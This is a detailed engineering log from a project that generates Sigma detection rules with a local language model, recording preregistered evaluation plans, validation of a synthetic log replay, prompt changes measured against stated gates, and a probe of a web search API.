score rules. Its known limits: the 2 recordings without JSON (EVTX only; reading EVTX would need a new dependency),
and the value types it raises "cannot evaluate" for (none occurred here).

---

## 2026-10-05 — R9.2 synthetic replay: design and validation plan (PROPOSED; fixed once the user settles the open points)

User: "I want to understand more about the synthetic replay, like how do you know it should work and we are not
making this to have good results" → "yes, write that first". **Nothing is built and nothing is scored until the
open points below are decided; after that, the builder and the measures are frozen before they touch our rules.**

**What it measures — and what it does not.** "If the behaviour the human rule targets happened, would our rule
fire?" The events are built from the human rule, so it is still agreement with the human's view — at the level of
detection logic (fields, modifiers, conditions, log source), not strings. It does **not** show that a rule catches
the real attack; only real logs do (lab detonation, 5.6). This is stated with every result.

**How it could flatter us, and how it could punish us.** (1) Building an event means filling text around the
human's fragments; any context we invent (e.g. a realistic command line around `-enc`) could make our rule fire for
our words, not its logic. (2) A very broad rule of ours would fire on almost any built event. (3) Minimal events
hold only the fields the human rule uses, so a rule of ours that also requires another field (e.g. the parent
process) cannot fire — this punishes specificity. Each is either removed by the construction rule or measured.

**The event builder (frozen before use).** For each rule (pySigma-parsed, as the evaluator): the condition tree is
put in disjunctive normal form with NOT pushed down to the atoms; **each conjunction is one way the rule can fire →
one event** (at most 20 per rule, in a fixed order; the cap is reported). Values are **minimal, nothing invented**:
a wildcard string becomes its literal parts (`*` → nothing, `?` → `x`); several string atoms on one field are joined
by one space, starts-with parts first and ends-with parts last; a number is itself; `|gt N` → N+1, `|lt N` → N−1;
`|cidr` → the network's first host; `|exists: true` → the field with `x`, `false`/null → field absent; booleans as
written; `|fieldref` → both fields `x`; an expansion → its first alternative; a keyword → the field `Message`.
Negated atoms are satisfied by leaving their field out (a missing field matches no pattern); when the same field is
set by a positive atom, the evaluator checks the negation holds. A regex atom, a contradiction (e.g. one field equal
to two values), or an event the evaluator says the source rule does not fire on → **"cannot build"**, listed with
the reason, never patched. Events carry only the fields their conjunction needs, plus the source rule's log source.

**Log-source applicability (OPEN POINT 2).** Proposed: our rule sees an event when every log-source field our rule
names (category, product, service) equals the event's, or the event's leaves it unnamed. Also reported: firing with
log source ignored (logic only), so log-source misses (already S3) and logic misses are told apart.

**Measures for our rules (OPEN POINT 1 on the unit).** Per case: **hit** — the case's rules fire on at least one of
the human rule's events (proposed primary: **any rule of the case**, as deployed; first rule secondary); **coverage**
— the share of the human rule's events caught; **breadth** — the share of the *other* cases' event sets our rules
fire on (an early warning of false alarms: a broad rule cannot look good on hit without showing here); **miss
reasons** — rule does not parse / log source / a field our rule requires is absent from the event / value mismatch.

**Validation — on cases whose answer is known, before scoring any of our rules (thresholds: OPEN POINT 3).**
- **V1 Builder self-check:** each rule fires on its own built events (SigmaHQ's 136 recordings' rules and the
  corpus's 303 gold rules). Proposed pass: **≥ 95% of buildable rules**; every failure listed.
- **V2 Real vs synthetic, SigmaHQ's recordings (the strongest test):** for every pair (rule X, recording of rule Y)
  among the 136, *real* = X fires on Y's recorded events (the validated evaluator: 136 self-pairs + the 45 related
  pairs found 2026-10-04), *synthetic* = X fires on events built from Y's rule. Proposed pass: **synthetic false
  fires on real non-pairs ≤ 1%**; the synthetic hit rate on the 45 related pairs is **reported, not thresholded** —
  it measures how much minimal events under-detect compared with real logs (the size of bias 3).
- **V3 Unrelated rules stay quiet:** each corpus gold rule against the other gold rules' events. Proposed pass:
  **≤ 2% of pairs fire**, each listed (related campaigns may overlap genuinely).
- **V4 A known ordering:** the May code is worse than today's (held-out, k = 3: log source 0.072 vs 0.439). Proposed
  pass: replay hit, today − May, **95% CI above 0** (paired by case, mean of 3 runs).
- **V5 Null baseline:** each case scored with *another* case's generated rules (a fixed derangement, seed 0) on
  today's held-out runs. Proposed pass: **null hit ≤ 5%** and far below the real hit.
**If any of V1, V2, V3, V4, V5 fails, the replay is not used for our rules, and that is reported.** A builder bug found
during validation gets a test first; the first-pass and final validation numbers are both reported.

**Then, and only then, our rules:** today's held-out runs (`main_heldout_r1–r3`, never tuned on) and the fresh-report
runs of today's pipeline (`c41A_confirm_r1–r3`) as primary, k = 3 each; the tuning runs descriptive; the May runs for
context. No builder or measure change after our scores are seen.
**Open points settled by the user (2026-10-05), before anything is built — the design above is now FIXED:**
(1) unit: **any rule of the case** is primary (first rule secondary); (2) log-source applicability: **lenient on
fields the human rule's log source leaves unnamed** (log-source-ignored firing also reported); (3) validation
thresholds **as proposed**: V1 ≥ 95%, V2 synthetic false fires on real non-pairs ≤ 1% (related-pair hit reported),
V3 ≤ 2%, V4 today − May 95% CI above 0, V5 null hit ≤ 5% and far below the real hit.

### R9.2 amendment (user, 2026-10-05, before anything is built): our rule may catch the attack another way
User: "a lot of the attack vectors written by the human were not even present on the PoC, so do you think is really
that bad that we don't have exactly what the human have? maybe it will trigger even without what the human wrote"
→ "yes, add them to the design". The point holds: two valid rules can catch one attack through different evidence,
and in real logs both would be present. Events built from a human rule hold only that rule's evidence, so **a replay
hit means "catches what the human targeted"; a miss is ambiguous** — the replay is a **lower bound**, conservative
against our rules (as S3, S5 and S5v are). The size of this bias on known data is V2's related-pair hit rate (of the
45 real "different rule, same recorded attack" pairs, the share synthetic events also catch) — reported as such.
Added to the fixed design:
1. **Events from every human rule for the report.** Besides the gold rule, the other human-written SigmaHQ rules for
   the same report, by the definition already used for Pany (`alternative_logsources.py`: an emerging-threats rule
   citing one of the case's input URLs, a URL cited by more than 5 rules linking nothing). **Primary hit: our rules
   fire on the events of any human rule for the report**; hit on the gold rule's events alone is reported as well
   (the measure first fixed). Coverage and breadth use the same union; V3 stays on gold rules; V4 and V5 are applied
   to the primary hit.
2. **Misses sorted.** A missed case is a **"report-grounded miss — plausible different detection, unverified"** when
   one of the case's rules parses and every one of its detection values that can be judged (≥ 3 characters) occurs in
   the report's text (`diagnose_detection.grounded`, the pages + fetched PoC code), at least one value judged; other
   misses are "ungrounded". Reported apart; never counted as a hit.
3. **Real logs for the question itself.** Whether a rule fires without the human's evidence is settled only by real
   attack logs. Lab detonation (5.6) chooses 2–3 reports that are **report-grounded misses**, reproducible in the
   user's lab, preferably held-out or fresh reports; the user runs the lab (never operated by Claude); the recorded
   logs are scored with the validated evaluator for both our rules and the human rules.
**Not done, on purpose:** no events are built from the report text — our rules are written from that same report,
so they would fire almost by construction.

### R9.2 build: two precisions fixed before the validation runs (2026-10-05)
Written while building `eval/validate_replay.py`, before it has run: (a) V5's "far below the real hit" means **the
null hit is at most half the real hit** (as well as ≤ 5%); (b) V1 is checked on both rule sets — SigmaHQ's recording
rules and the corpus's gold rules — and **must reach 95% in each** (the stricter reading). V2 compares logic only
(the recordings carry no log-source label to apply), as the evaluator's validation did. V4 and V5 necessarily compute
today's held-out replay hit; it is reported as the primary result only after all five tests pass.

### R9.2 validation: the replay does not pass (V4 fails) — it is not used to score our rules
Code committed before running (`39c20c8`). **First pass crashed** (a corpus gold rule has a number among its
keywords: the builder crashed, the matcher would have said "cannot evaluate"); fixed with tests first (`1a9dba3`;
the matcher's own validation re-run: unchanged, 132 of 136). Second pass (`eval/validate_replay.py` →
`eval/results/replay_validation.json`), no other change:
- **V1 pass** — recordings' rules 134 of 134 buildable (2 unbuildable: regex), gold 419 of 420 (17 of 437 unbuildable;
  cannot-build: regex 33 / 41 conjunctions). The 1 failure, `10ac0730` (nsswitch.conf, CVE-2025-32463): `endswith:
  /etc/nsswitch.conf` and not exactly `/etc/nsswitch.conf` — the minimal value is the excluded path; "nothing
  invented" cannot add a prefix. Explained, a limit of the construction.
- **V2 pass** — synthetic false fires on real non-pairs **31 of 18,046 (0.17%)**, mostly related rules (e.g. "Renamed
  AdFind Execution" on "PUA - AdFind.EXE Execution": minimal events lack the fields a real event has, so some NOT
  conditions hold). **Related real pairs caught: 15 of 44 (34%)** — the measured size of the under-detection bias:
  minimal events miss about two thirds of the cases where a different rule fires on the same recorded attack.
- **V3 pass** — unrelated gold rules: 9 of 182,378 pairs fire.
- **V4 FAIL** — replay hit on held-out, k = 3: May 0.046, today 0.086, **+0.040, 95% CI [−0.017, +0.098]** (n = 58);
  the CI is not above 0.
- **V5 pass** — shuffled rules 0.006 vs real 0.086.
**Verdict under the plan: not all pass → the synthetic replay is not used to score our rules.** No design change is
made to rescue it (that would be choosing the measure after seeing it). **Reading:** the replay is **specific but
insensitive** — when it fires it means something (V2, V3, V5), but minimal events built only from a human rule's
own values rarely catch a different rule (34% on real pairs), and our rules — May's or today's — rarely fire on them
(4.6%, 8.6%), so it cannot rank two versions of the code known to differ (log source 0.072 vs 0.439; S5 +0.158).
This agrees with S5v: our rules seldom share the human rules' values. **It leaves "does the rule fire?" to real logs**
(5.6 lab detonation; R10 benign logs). The tools stay (validated evaluator; builder; scoring) for real-log replay.

---

## 2026-10-05 — Pipeline quality, part A (no behaviour change): M1 and H8

User: "write the chapter 4 notes first, and then lets work on the pipeline quality" → order agreed: A (M1, H8), then
#1 ATT&CK retrieval query, #2 the technique cap, #3 the review prompt's Citrix example, #4 temperature 0, #5 defect 11,
#6 labels/imperatives, #7 a shorter analysis answer.
**M1** (prompt review §5): every row now records the rules **as the rule writer wrote them, before review**
(`pre_review_rules`: the last generation the final review processed) and the review's list of changes
(`review_changes`), in the metadata and `DIAGNOSIS_FIELDS`. The rules a user gets are unchanged. Why: only reviewed
rules were saved, so review's effect (it once merged three rules into one) could not be measured. Tests first (3, seen
to fail).
**H8** (prompt review §5 item 8): the five prompts nothing calls are deleted — `ENTITY_EXTRACTION`, `TTP_MAPPING`
(the pre-combined analysis), `RULE_VALIDATION`, `RULE_OPTIMIZATION` (the pre-combined review), `WEB_SEARCH_QUERIES`.
Checked: the 8 prompts in use are identical to before; the author's section comments are kept. Tests first (1, seen to
fail). 750 pass.

---

## 2026-10-05 — Change 42 (#1): the analysis searches ATT&CK with the attack-vector summary, then the text

**Diagnosis first** (new `eval/probe_mitre_query.py`, tests first, 5, seen to fail; offline — the local index and the
saved pages, no model call). The analysis stage's ATT&CK search (5 results, given to the model as "MITRE context") used
`combined_text[:500]`. On the tuning cases those 500 characters are mostly the input URLs, a page header and, e.g. on
Securelist, the whole site menu ("Dark mode off / Securelist menu / English Russian Spanish…"). The embedding model
reads at most 256 word pieces (~1,000 characters). Three queries, fixed before looking, on `c41A_tuning60`'s 42 cases
whose gold rule names techniques — a gold technique among the 5 results:
**current 3 of 42** (parent 6; mean recall 0.071) · **attack-vector summary 12 of 42** (14; 0.226) · **summary then the
current text 14 of 42** (14; 0.239).
**Change 42** (tests first, 2: 1 seen to fail, 1 holds the fallback): the query is `format_vector_summary(attack
vector)` followed by `combined_text[:500]`. Chosen over the summary alone because when the attack-vector stage finds
nothing its summary is a fixed sentence, and the text keeps the search informed. 757 pass. Measured in a run with #2
(plan below, fixed before the run).

---

## 2026-10-05 — Change 43 (#2): the technique limit is a limit, not a target; and the three-arm run's plan

**Why:** Change 32's "List at most the 10 most relevant techniques" became a quota. Techniques listed per case (the
analysis's `ttp_mappings`): `p2f_product60` (before Change 32) median 5, exactly 10 in 5 of 60, over 10 in 12;
`p2g_shared60`, `c36_yaml60`, `c41A_tuning60` (after) median 10, **exactly 10 in 42 / 41 / 44 of 60**. Gold rules tag 1
technique in 28 of 40 (Change 25 run). (Counted from the rows' saved `ttp_mappings`.)
**Change 43** (tests first, 2, seen to fail; Change 32's test now checks the ceiling in the new wording): instruction 5
of the analysis's ATT&CK part becomes "List the techniques most relevant first, as many as the text gives evidence for
and never more than 10; 10 is a limit, not a target". No typical number is suggested; the model decides. 759 pass.

### Run plan — fixed before the run (Changes 42 and 43, tuning set)
**Arms**, started together in the user's terminal (60 tuning cases, seed 0, `--no-web-enrich`, `run_resilient`, one run
each, frozen checkouts): **A** `1b90c44` (before 42 and 43; M1 records pre-review rules) → `c42A_tuning60.jsonl`;
**B** `ef6d118` (+ Change 42) → `c42B_tuning60.jsonl`; **C** the Change 43 commit (+ 42 + 43) → `c42C_tuning60.jsonl`.
B − A attributes Change 42, C − B Change 43; all three see the same server conditions.
**Change 42 — primary:** S4 (exact-technique F1, rules that parse; `compare_arms.py`), B − A, paired, bootstrap 95%
CI; parent-technique S4 reported too. **Mechanism:** cases whose analysis lists a gold technique (exact / parent),
A vs B (the offline retrieval check: 3 → 14 of 42). **Gate:** S4 B − A > 0, the mechanism higher in B, and neither S3u
nor S1 lower with a 95% CI entirely below 0.
**Change 43 — primary:** S4, C − B. **Mechanism:** techniques listed per case (median; cases with exactly 10), B vs C;
S4 precision. **Gate:** S4 C − B > 0, fewer cases with exactly 10, and the same guards.
**Guards (both):** S3u, S5u, S5vu, S1, rules per case, time; cut answers.
**If a change passes its gate:** a **confirmation set 3** — 60 of the 121 corpus cases never run (`draw_heldout.py
--exclude` every result file), drawn and committed before any run on it — k = 3 per arm, confirmed if the paired
95% CI's lower bound is above 0 (as Change 41's). Confirmation set 2 is spent (Change 41).
**Run plan amendment (user, 2026-10-05: "I won't be able to do the run of 10-20 hours right now"), before any run:**
the three arms run in **sessions of 20 cases** (`--sample 60 --seed 0 --limit 20`, then `--limit 40`, then `--limit
60`; `--limit` applies after the sample, and resume skips the cases done). In every session all three arms run
together, so each case's three versions see the same server state — the comparison is paired within case, as before;
sessions may be on different days. Everything else in the plan is unchanged.

---

## 2026-10-05 — #5, defect 11 diagnosed on today's pipeline: effectively fixed; no change

User: "do the defect 11 diagnosis first" (offline; the committed `diagnose_logsource.py`, definitions fixed
2026-09-24). Eight runs of today's pipeline — tuning `c41A_tuning60`, `c40A_tuning60`; confirmation set 2
`c41A_confirm_r1–r3`; held-out `main_heldout_r1–r3`:
- **First rule = the analysis's top suggestion, exactly (Change 26's measure): 49/57, 53/56, 54/59, 51/56, 52/57,
  48/58, 47/58, 49/55** (81–93%); a product added to it 0 in all eight, a service 1 (`main_heldout_r2`).
- **Overridden** (top suggestion's category right, rule's wrong — defect 11 as defined in 2.1): **1, 1, 3, 2, 3, 0, 0, 0**
  (baseline v2: 14 of 29 right suggestions were overridden).
- Where the wrong rules come from: **followed_wrong** (a wrong top suggestion, followed) 17, 20, 16, 15, 16, 10, 12, 12;
  **ranked_low** (the gold category offered as suggestion 2 or 3) 10, 6, 11, 14, 14, 13, 12, 13; wrong_elsewhere 0–8.
- The gold category is in **some** rule of the response in 30/57, 34/56, 39/59, 31/56, 34/57, 35/58, 36/58, 34/55 —
  4–10 more than in the first rule.
- Typical confusions (gold → top suggestion → rule, `c41A_confirm_r1`): file_event → process_creation (5),
  process_creation → webserver (4), registry_set → process_creation (3).
**Reading:** defect 11 is fixed by Changes 26 and 29 (status FIXED, measured); the rule writer follows the
recommendation. The remaining log-source error is the analysis's pick — wrong (followed) or right but not first —
which is R7 (Change 38's attempt failed). For the assistant, the analyst's choice among the suggestions (Change 34)
is the measured lever (5.3: S5 +0.144 when the analyst is right). Pipeline-quality item #5 closes without a change.

---

## 2026-10-05 — #3, the review prompt's Citrix example: never copied (0 of 2,540 saved reports)

User: "continue with #3". `COMBINED_REVIEW` item 8 ("PoC placeholder leakage") illustrates replacing a
placeholder-looking path with its stable prefix using a value from the Citrix demo report: `/metadata/samlidp/asdf` →
`|startswith: '/metadata/samlidp/'` (Inbox 2026-09-28). Measured before any change:
- `samlidp` occurs in **no retrieval collection** (all five), **no saved page or PoC file**, and **no gold rule** — so in a
  rule it could only come from this prompt.
- `count_example_copies.py` gains the count (`REVIEW_EXAMPLES`, `review_copies`; test first, seen to fail).
- **Every result file (45 files, 2,540 case rows, all code versions since September): `samlidp` appears 0 times** — in
  no rule and in no other saved field.
**Reading:** unlike the attack-vector prompt's examples (copied 1–6 times per 60 before Changes 27/30/39), this one
has never leaked; a run could not measure a fix (0 → 0). Decision for the user: replace it on principle (placeholders,
not real-case values) together with the next review-prompt change, or leave it. Pipeline-quality #3 is measured.

## 2026-10-05 — Change 44 (#3): the review prompt's illustration uses placeholders

User: "bundle the fix". `COMBINED_REVIEW` item 8: `/metadata/samlidp/asdf` → `|startswith: '/metadata/samlidp/'` becomes
`/<app path>/<random token>` → `|startswith: '/<app path>/'`; the point it illustrates (a placeholder path → its stable
prefix) is kept. Done on principle (never copied: 0 of 2,540). As in Change 30 the placeholders are counted markers
(`REVIEW_EXAMPLES` = `samlidp`, `<app path>`, `<random token>`), so a copied placeholder would show. Tests first (3: 2
seen to fail; the third holds the markers). 763 pass. **Measure:** with the next review-prompt change's run — copies in
rules (expected 0 → 0) and that run's guards. The Change 42/43 arms are frozen checkouts without it (no confound).

---

## 2026-10-05 — #7, the analysis answer's length: measured; the cut answers' ends now recorded

User: "continue with #7". New `eval/analysis_length.py` (tests first, 3, seen to fail; offline, from the rows' call
records). Ten runs of today's pipeline and before (`c36_yaml60`, `c40A_tuning60`, `c41A_tuning60`, `c41A_confirm_r1–r3`,
`main_heldout_r1–r3`, `p2f_product60`):
- **Finished analysis answers: median 2,106–2,409 tokens, p90 3,734–5,021, max 5,781–12,658** — far below the 16,384
  limit; median 44–134 s per answer.
- **Cases whose every analysis attempt was cut (no analysis at all): 0–2 per run of 60**, and **the same cases recur**:
  `5de632bc` (REvil/Kaseya) in 3 of 10 runs (all three confirmation runs), `9a2d8b3e` and `54e57ce3` (Emotet) in 2,
  `6f6afac3`, `965fff6c` in 1. Cases with any cut attempt: 0–4 per run.
- **What fills the saved analysis (JSON characters): indicators 56%**, techniques 26%, log-source suggestions 13%, attack
  summary 5% (median indicators 3,272 characters). The techniques are capped at 10; **the indicators have no limit**.
- The recurring cases are long (40,000–62,000 characters; median of the other tuning cases 19,963), several
  indicator-heavy (a quick count, not a committed tool: REvil/Kaseya ~723 domain-like strings, Emotet ~219 hashes and
  ~217 domains, CSharp Streamer ~62 hashes) — but `9a2d8b3e` (29 hashes) and `965fff6c` (none) are not lists.
**Hypothesis, not yet measured:** the model copies out long indicator lists until it runs out. Answers are not saved,
so: **the call record now keeps the last 2,000 characters of an answer cut at the limit** (`cut_tail`, telemetry +
`OllamaLLMClient`; None for finished answers; no answer, retry or rule changes). Tests first (3, seen to fail). 769 pass.
The Change 42/43 arms are frozen checkouts from before this, so their sessions will not record tails; the first run from
`main` after them will. A change (e.g. a limit on indicators, worded as a limit, not a target — Change 43's lesson — or
the indicator list as its own call) waits for what the tails show.

---

## 2026-10-05 — Change 42/43 run: session 1 done; sessions 2 and 3 run together overnight

Session 1 (cases 1–20, started ~17:28 EDT after all three preflights passed) finished ~19:50: **20 of 20 rows in each
arm, the same 20 cases in all three, 0 errors**, no stop, relaunch or give-up lines; mean ~6.6–7.0 min per case. The
three worktrees are unchanged (A `1b90c44`, B `ef6d118`, C `7dd5964`, no edits). **No scores read** (the plan reads them
only when all 60 are done in all arms).
User: "can you start the other 40, so I can leave it all night running." **Sessions 2 and 3 are run as one session of
40 (`--limit 60`) at ~20:00 EDT**, all three arms together, as the plan requires (same night, same cases, same order;
the run resumes after the 20 saved rows). The only difference from the logged plan is one long session instead of two
short ones; the cases and the comparison are unchanged. The tunnel answered (HTTP 200) right before; the full preflight
was not repeated (same frozen code that passed it ~3 hours earlier and has just run 20 cases cleanly).

---

## 2026-10-06 — Changes 42/43, tuning run: 42 passes its gate narrowly, 43 fails

The overnight session ended 01:12–01:18 EDT (last rows of A, B, C): **60 of 60 rows in each arm, the same 60 cases, 0 errors**, no stop, relaunch or
give-up lines; `summarise.py` verdict **CITABLE** for A, B and C. Before reading any score, the measures the run plan
names that no committed tool computed (S4 by parent, S4 precision, the analysis lists a gold technique exact/parent,
techniques listed, exactly 10) were added to `compare_arms.py` (`ATTACK`; tests first, 4, seen to fail; `3af5c32`). Check
against an earlier logged count: `c41A_tuning60` lists exactly 10 in 44 of 60 (logged 44) and 42 cases' gold rules name
techniques (logged 42). 773 pass. All numbers below from `compare_arms.py`, one run per arm, paired, bootstrap 95% CI.

**Change 42 (B − A), primary S4:** 0.193 → 0.212, **+0.019 [−0.047, +0.088]** (n = 37); by parent +0.039 [−0.060,
+0.134]; precision +0.032 [−0.009, +0.079]. **Mechanism:** the analysis lists a gold technique in **17 → 18 of 42**
cases exactly, **26 → 26** by parent. Guards: S3u +0.033 [−0.033, +0.100], S5u +0.076 [−0.011, +0.169], S5vu +0.024
[−0.011, +0.067], S1 +0.033 [−0.033, +0.100], rules +0.05, seconds +8 [−20, +36], tokens +3,367 [−89, +7,131]; cut
answers A 1 call in 1 case, B 0. **Gate (S4 > 0, mechanism higher, no guard CI entirely below 0): passed — narrowly:**
the mechanism rose by one case exactly and not at all by parent, so the S4 gain is not shown to come through it. The
offline retrieval check (a gold technique among the 5 results: 3 → 14 of 42) did not carry into the list the model
writes: in A it already listed a gold technique in 17 of 42 without that retrieval.
Post-hoc (not a gate measure): Change 42 also lowered the quota — exactly 10 listed in **49 → 40 of 60** (−0.150
[−0.250, −0.067]); mean listed 8.93 → 8.18. Why is not measured.

**Change 43 (C − B), primary S4:** 0.206 → 0.171, **−0.035 [−0.102, +0.030]** (n = 40); by parent −0.070 [−0.155,
+0.012]; precision −0.019 [−0.078, +0.041]. **Mechanism:** exactly 10 listed **40 → 35 of 60** (−0.083 [−0.200,
+0.033]); mean listed 8.18 → 7.63; median 10 in all three arms. A gold technique listed **18 → 15 of 42** exactly, **26
→ 21** by parent (−0.119 [−0.238, 0.000]): the shorter lists dropped right techniques as well as padding. Guards: S3u
−0.017 [−0.083, +0.033], S5u −0.036 [−0.125, +0.044], S5vu +0.003, S1 −0.033 [−0.100, +0.033], rules +0.17, seconds
+4. **Gate (S4 > 0, fewer exactly 10, guards): failed** (S4 lower).
Run-to-run scale for reading these: arm A (same pipeline as `c41A_tuning60` a day earlier) lists exactly 10 in 49 of
60, that run in 44.

**Per the plan:** Change 43 is removed (it failed its gate); Change 42 goes to confirmation set 3 (60 never-run cases,
drawn and committed before any run, k = 3 per arm, confirmed if S4's paired 95% CI lower bound is above 0) — both
pending the user's word. Expectation, stated before any confirmation run: with a +0.019 tuning effect and its mechanism
flat, a lower bound above 0 is unlikely.

---

## 2026-10-06 — Change 43 removed; the ceiling of 10 stays

User: "remove change 43" (it failed its gate: S4 C − B −0.035 [−0.102, +0.030]). The analysis prompt's ATT&CK item 5
returns to Change 32's "List at most the 10 most relevant techniques, most relevant first". Tests first
(`test_change43_removed.py`, 2, and Change 32's `test_the_list_has_an_end` restored; 3 seen to fail); Change 43's own
tests (`test_technique_cap.py`) deleted with it (in history at `7dd5964`). 773 pass. Checked: `prompts.py` now differs
from arm A's (`1b90c44`) only by Change 44.
**The user's concern:** without a limit the list "got stuck kinda on a loop". That is defect 19 (2026-09-24: 13 real
techniques, then 336 invented `T1562.001 … T1562.339`, 116,776 characters, until the client timeout), before Change 32
existed. Change 43 never removed the ceiling ("never more than 10"); both wordings keep it. In this run
(`count_techniques.py`): **no arm listed more than 10 in any case (max 10 in A, B and C)**; answers cut at the output
limit: A 1 case, B 0, C 0; invented IDs A 0, B 0, C 2 cases (dropped by Change 31's check). The backstops behind the
prompt's ceiling: the output limit (Change 24, 16,384 tokens, two retries) and the ID check (Change 31). There is no code
cap at 10 — the model's list is used as written.

---

## 2026-10-06 — Change 42: confirmation plan (confirmation set 3) — fixed before any confirmation run

User: "design the confirmation". Change 42 passed its tuning gate narrowly (S4 +0.019 [−0.047, +0.088]; mechanism
17 → 18 of 42), so by the plan it is tested on fresh cases.
**Cases:** `eval/manifest_confirm3.jsonl` (`2ece908`), 60 drawn by `draw_heldout.py` (seed 0) from the **121 corpus
cases never run**: every result file in `eval/results` and in every arm's worktree (`../SigmaAssistant-*/eval/results`,
smoke runs included, 367 files) and two scratch pilots counted as run; checked: 0 overlap with the first held-out set,
confirmation set 2 and any result file. Looked at before the runs: categories only (process_creation 28, webserver 11,
none 7, file_event 6, proxy 3, registry_event 2, image_load 2, registry_set 1) and that **50 of the 60 gold rules name a
technique** (S4's possible n).
**Arms** (frozen worktrees; differ only by the ATT&CK query — checked, `git diff` of `backend/`: the 2 query lines):
- **A** `e321ed9` (branch `confirm3-before`, never merged) = `2ece908` without Change 42 (the analysis stage's
  `stage_analysis.py` is byte-identical to `1b90c44`'s; Change 42's test deleted, a test of the old query added;
  772 pass) → `../SigmaAssistant-c42confA`, `c42A_confirm_r1/r2/r3.jsonl`.
- **B** `2ece908` = `main` (Change 42 in, Change 43 removed) → `../SigmaAssistant-c42confB`,
  `c42B_confirm_r1/r2/r3.jsonl`.
Both carry everything else in `main`: Change 32's ceiling of 10, Change 44, and the cut answers' tails (#7).
**Flags:** `--manifest eval/manifest_confirm3.jsonl --no-web-enrich`, no `--sample`, `run_resilient`, k = 3 runs per arm.
**Schedule (the user's sessions):** run N of A and run N of B always run **together** (one tab each), so each pair
sees the same server conditions; one pair per session, 60 cases (at set 2's pace, 368–399 s per case with two runs
at once, ~6–7 hours); a pair cut short is resumed together. Preflight (VPN on) before each session.
**Nobody reads any confirmation row or score until all six runs are finished** (progress checks read counts and
errors only).
**Primary:** S4 (exact-technique F1, rules that parse), B − A, each case's value the mean of its 3 runs, paired over
the cases every run has (`compare_arms.py --a r1 r2 r3 --b r1 r2 r3`, bootstrap 95% CI, 10,000, seed 0). **Confirmed
if the CI's lower bound is above 0**; otherwise not confirmed (reported as is).
**Secondary, descriptive** (`compare_arms.py`, case = mean of 3 runs): mechanism — the analysis lists a gold technique,
exact and by parent (Tgold, Tgoldp); S4 by parent, S4 precision; techniques listed and exactly 10 (Tn, T10 — the tuning
run's post-hoc observation, 49 → 40 of 60, named here before it is tested); guards S3u, S5u, S5vu, S1, S3, S5, S5v,
rules per case, time, tokens; consistency across the 3 runs; contamination-flagged cases apart.
**Also read from these six runs (they do not decide Change 42):** Change 44's measure (`count_example_copies.py`:
copies of `samlidp`, `<app path>`, `<random token>` in rules; expected 0 → 0) and #7's cut answers
(`analysis_length.py`, and the recorded tails).
**Decision:** confirmed → Change 42 stays. Not confirmed → by the working rule it is removed (the user's word), and
reported as a negative result next to the retrieval measurement (3 → 14 of 42), which stands on its own.
**Expectation, written before any run:** with a +0.019 tuning effect and the mechanism flat (+1 case), a lower bound
above 0 is unlikely.

---

## 2026-10-06 — Change 42 kept without a confirmation run (user)

User: "if it is slightly ahead, why remove it? why don't we just leave it. I think 3 runs is way too much time
wasted." **Change 42 stays in `main`; the confirmation plan above (`cd4e25c`) is not run** — dropped before any run,
no confirmation row exists. Confirmation set 3 (`eval/manifest_confirm3.jsonl`) stays unused and available; the
worktrees `../SigmaAssistant-c42confA/B` and the branch `confirm3-before` are kept (user: keep everything).
**Basis for keeping it** — a fix, not a measured gain: the old search read the page's first 500 characters, often URLs
and a site menu; with the attack-vector summary first, a gold technique is among the 5 results in 14 of 42 tuning cases
instead of 3 (`probe_mitre_query.py`). In the tuning run no guard was worse (S3u +0.033, S5u +0.076, S1 +0.033, all CIs
crossing 0; time +8 s [−20, +36]).
**What may be claimed:** the retrieval improved. **What may not:** that Change 42 raises the ATT&CK score — S4 +0.019
[−0.047, +0.088] in one tuning run, a gap the size of run-to-run variation, never tested on fresh cases (CH6 §6.5e).

---

## 2026-10-06 — Web enrichment, step 1: a probe of Ollama's web search (plan fixed before any query)

User: "What about we work on trying to make possible the web enrichment" … "Do the probe." The stage exists but has
been a silent no-op since the pipeline went all-local (`OllamaLLMClient` inherits the empty `web_search`). Provider
settled 2026-09-23 (Parking lot): **Ollama's web search API** (`POST https://ollama.com/api/web_search`, `query`,
`max_results` ≤ 10 → `title`, `url`, `content`), the user's key in `.env` (`OLLAMA_API_KEY`; never printed or saved).
The user's questions, answered with this probe's data: is a found human rule a problem, and should the query be the
CVE ID or the title?
**What leaves the machine:** only the query string, to ollama.com. **What is saved:** the raw results locally in
`eval/web_snapshots/` (third-party page text; gitignored, like `eval/snapshots/`); the measures (URLs, domains, counts)
in `eval/results/web_probe_tuning60.json` (committed).
**Cases:** the 60 tuning cases (`--sample 60 --seed 0`). **Queries, two variants:**
- **stage** — exactly what the stage would send: the report preprocessed offline from its snapshots, then
  `WebEnrichStage._build_search_query` (CVE IDs from the user's own message, else the pages' titles, plus "exploit
  detection indicators of compromise"); one per case.
- **cve** — the CVE IDs the report's text mentions (up to 3, most frequent first), for the cases that mention any;
  to compare a CVE query with the title query on the same cases.
`max_results` 5 (the API's default, what the stage would use); one query at a time, 1 s apart; an error (e.g. a rate
limit) is recorded, retried once, and the probe stops after 3 errors in a row.
**Measures, per query, fixed now:** HTTP status, seconds, results returned; per result: domain, content characters,
and four flags —
- **own page** — the result is one of the case's input URLs (scheme, `www.`, trailing `/` ignored);
- **rule site** — a detection-rule publisher, by a list fixed now: `github.com/SigmaHQ`, `sigma.nasbench.dev`,
  `detection.fyi`, `socprime.com` (and subdomains), `uncoder.io`, `research.splunk.com`, `github.com/splunk/security_content`,
  `github.com/elastic/detection-rules`; and **Sigma text** — the content holds `logsource:`, `detection:` and
  `condition:` (a Sigma rule on any site);
- **gold leak** — the gold rule's `id` or its `title` appears in the result's title, URL or content (case-insensitive);
- **adds the human's values** — values of the gold rule (≥ 6 characters; `diagnose_detection.grounded`, as CH6 §6.5c)
  found in the result's content but **not** in the report's text; and gold techniques (IDs) found in the result but not
  in the report.
Reported per variant: cases with ≥ 1 result; results per case; own-page, rule-site, Sigma-text and gold-leak results
and cases; the human's values the report lacks, how many the results add (all results / excluding leaks and rule
sites); same for techniques; median seconds; errors. Offline counts for the CVE question: queries that contain a CVE
ID, and reports whose text mentions one.
**Not decided by the probe:** nothing is changed in the pipeline; whether and how to build the stage (filter,
hand-on, evaluation) is decided with the user after it.
**Probe, first pass (2026-10-06):** 25 searches answered (~1 s each, 5 results each), then **HTTP 429 "you have reached
your web search hourly request limit, upgrade for higher limits"** on the next 3, and the probe stopped as planned
(16 cases' stage queries and 9 CVE queries answered). **The free account allows about 25 searches per hour** —
enough for the assistant (one search per report), so evaluation must search once and reuse saved results.
